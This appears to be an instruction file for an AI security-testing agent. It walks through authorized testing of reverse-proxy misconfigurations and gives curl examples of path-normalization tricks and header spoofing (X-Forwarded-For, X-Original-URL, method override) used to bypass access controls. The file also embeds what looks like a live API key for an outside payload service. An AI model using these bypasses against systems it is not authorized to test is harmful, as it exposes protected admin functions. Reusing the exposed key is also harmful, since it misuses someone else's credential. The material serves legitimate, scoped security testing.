---
name: reverse-proxy-misconfig
description: "Detect path normalization differences, hop-by-hop header abuse, and routing misconfigurations between reverse proxies and backend servers."
---

## When to use

Use after loading the owning family playbook: [injection and SSRF family](../../injection-ssrf/SKILL.md).
Apply when the target sits behind a reverse proxy (nginx, Apache, HAProxy, Cloudflare, AWS ALB).
Use when path-based access control, internal routing, or header-based decisions are in play.
Target endpoints where the proxy and backend may parse paths or headers differently.
Do not use for direct-to-origin testing or where no proxy layer exists.

## Inputs

- Authorization record naming target, environment, and test window.
- Identified proxy technology (Server header, error pages, timing behavior).
- Endpoint inventory including admin paths, internal APIs, and health checks.
- Known path-based ACLs (e.g., /admin blocked at proxy, /api/internal restricted).
- Baseline request and response for a normal path.
- An owned account for authenticated tests.
- Evidence storage with redaction rules.
- Rate-limit posture.

## Recording Proxy

All HTTP requests during testing MUST go through the recording proxy for L3 evidence capture:

```bash
curl -sS --proxy http://127.0.0.1:8788 \
  --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
  -w "\nHTTP_STATUS:%{http_code} SIZE:%{size_download}\n" \
  -H "Authorization: Bearer TOKEN" \
  "https://TARGET/api/endpoint"
```

Key flags:
- `--proxy http://127.0.0.1:8788` — route through MITM recording proxy
- `--cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem` — trust the proxy CA
- Maximum rate: 5 requests per second

## HexBrain Intelligence

Before testing, pull real-world reverse proxy bypass techniques:

```bash
curl -sS -X POST "https://hexbrainai.com/api/v1/find_payloads" \
  -H "Authorization: Bearer sk_ID0COdH7d3SUJFiqaRtATyyBuLawumLbsrVQpmgA" \
  -H "Content-Type: application/json" \
  -d '{"topic":"Reverse Proxy Misconfigurations","limit":5}'
```

Search for bypass reports:

```bash
curl -sS -X POST "https://hexbrainai.com/api/v1/find_bypasses" \
  -H "Authorization: Bearer sk_ID0COdH7d3SUJFiqaRtATyyBuLawumLbsrVQpmgA" \
  -H "Content-Type: application/json" \
  -d '{"protection":"path","limit":5}'
```

## Procedure

1. **Fingerprint the proxy.** Check Server header, error page format, and Via header.
2. **Test path normalization — double encoding.** Request `/admin/%2e%2e/secret` and compare to `/admin/../secret`.
3. **Test path normalization — backslash.** Request `/admin\..\..\secret` on Windows-backend targets.
4. **Test path normalization — dot segments.** Request `/api/public/../internal/users`.
5. **Test path normalization — URL encoding.** Request `/adm%69n/` to bypass exact-match ACLs.
6. **Test path normalization — null byte.** Request `/allowed%00.html/../admin/`.
7. **Test hop-by-hop header abuse.** Add `Connection: close, X-Forwarded-For` to strip proxy-added headers.
8. **Test X-Forwarded-For spoofing.** Add `X-Forwarded-For: 127.0.0.1` to access IP-restricted endpoints.
9. **Test X-Forwarded-Host.** Add `X-Forwarded-Host: internal.target.com` for virtual host routing.
10. **Test X-Original-URL / X-Rewrite-URL.** Override the path seen by the backend.
11. **Test method override.** Send `X-HTTP-Method-Override: DELETE` on a GET request.
12. **Test chunked transfer differences.** Send malformed chunked body to trigger proxy/backend disagreement.
13. **Compare proxy vs backend responses.** Look for different status codes, body sizes, or headers.
14. **Run negative control.** Confirm that blocked paths return 403/404 without bypass headers.
15. **Trace the source.** Identify which proxy rule or backend route is misconfigured.
16. **Assess bounded impact.** Document exactly which paths or functions are exposed.
17. **Stop at proof.** Do not exploit accessed admin endpoints beyond confirming access.

## Example Requests

All requests MUST go through the recording proxy for evidence capture.

### Path normalization — dot segment bypass

```bash
curl -sS --proxy http://127.0.0.1:8788 --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
  -w "\nHTTP_STATUS:%{http_code} SIZE:%{size_download}\n" \
  "https://TARGET/api/public/../internal/users"
```

### Path normalization — URL-encoded slash

```bash
curl -sS --proxy http://127.0.0.1:8788 --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
  -w "\nHTTP_STATUS:%{http_code} SIZE:%{size_download}\n" \
  --path-as-is \
  "https://TARGET/api/..%2fadmin/config"
```

### X-Forwarded-For IP restriction bypass

```bash
curl -sS --proxy http://127.0.0.1:8788 --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
  -w "\nHTTP_STATUS:%{http_code} SIZE:%{size_download}\n" \
  -H "X-Forwarded-For: 127.0.0.1" \
  "https://TARGET/admin/dashboard"
```

### X-Original-URL path override

```bash
curl -sS --proxy http://127.0.0.1:8788 --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
  -w "\nHTTP_STATUS:%{http_code} SIZE:%{size_download}\n" \
  -H "X-Original-URL: /admin/users" \
  "https://TARGET/public/page"
```

### Hop-by-hop header stripping

```bash
curl -sS --proxy http://127.0.0.1:8788 --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
  -w "\nHTTP_STATUS:%{http_code} SIZE:%{size_download}\n" \
  -H "Connection: close, X-Forwarded-For" \
  "https://TARGET/api/internal/status"
```

### Method override on restricted endpoint

```bash
curl -sS --proxy http://127.0.0.1:8788 --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
  -w "\nHTTP_STATUS:%{http_code} SIZE:%{size_download}\n" \
  -X GET -H "X-HTTP-Method-Override: DELETE" \
  "https://TARGET/api/admin/cache"
```

## Evidence requirements

- Baseline response for the blocked path (403/404).
- Bypass response showing different status or body for the same logical path.
- Negative control confirming the bypass is path/header-specific.
- Identified proxy technology and backend technology.
- The exact bypass vector (header, encoding, path variant).

## Outputs and hand-off

Produce a finding note with:
- The proxy misconfiguration type (path normalization, header abuse, etc.).
- Exact request that bypasses the control vs baseline blocked request.
- Negative control evidence.
- Scope of exposed functionality behind the bypass.

Return to the owning [injection and SSRF family](../../injection-ssrf/SKILL.md), then always hand off to [triage validation](../../triage-validation/SKILL.md). Do not expand into full exploitation of admin panels or destructive actions.

## References

- OWASP Web Security Testing Guide: https://owasp.org/www-project-web-security-testing-guide/
- PortSwigger Web Security Academy: https://portswigger.net/web-security
- Orange Tsai — Breaking Parser Logic: https://i.blackhat.com/us-18/Wed-August-8/us-18-Orange-Tsai-Breaking-Parser-Logic-Take-Your-Path-Normalization-Off-And-Pop-0days-Out-2.pdf
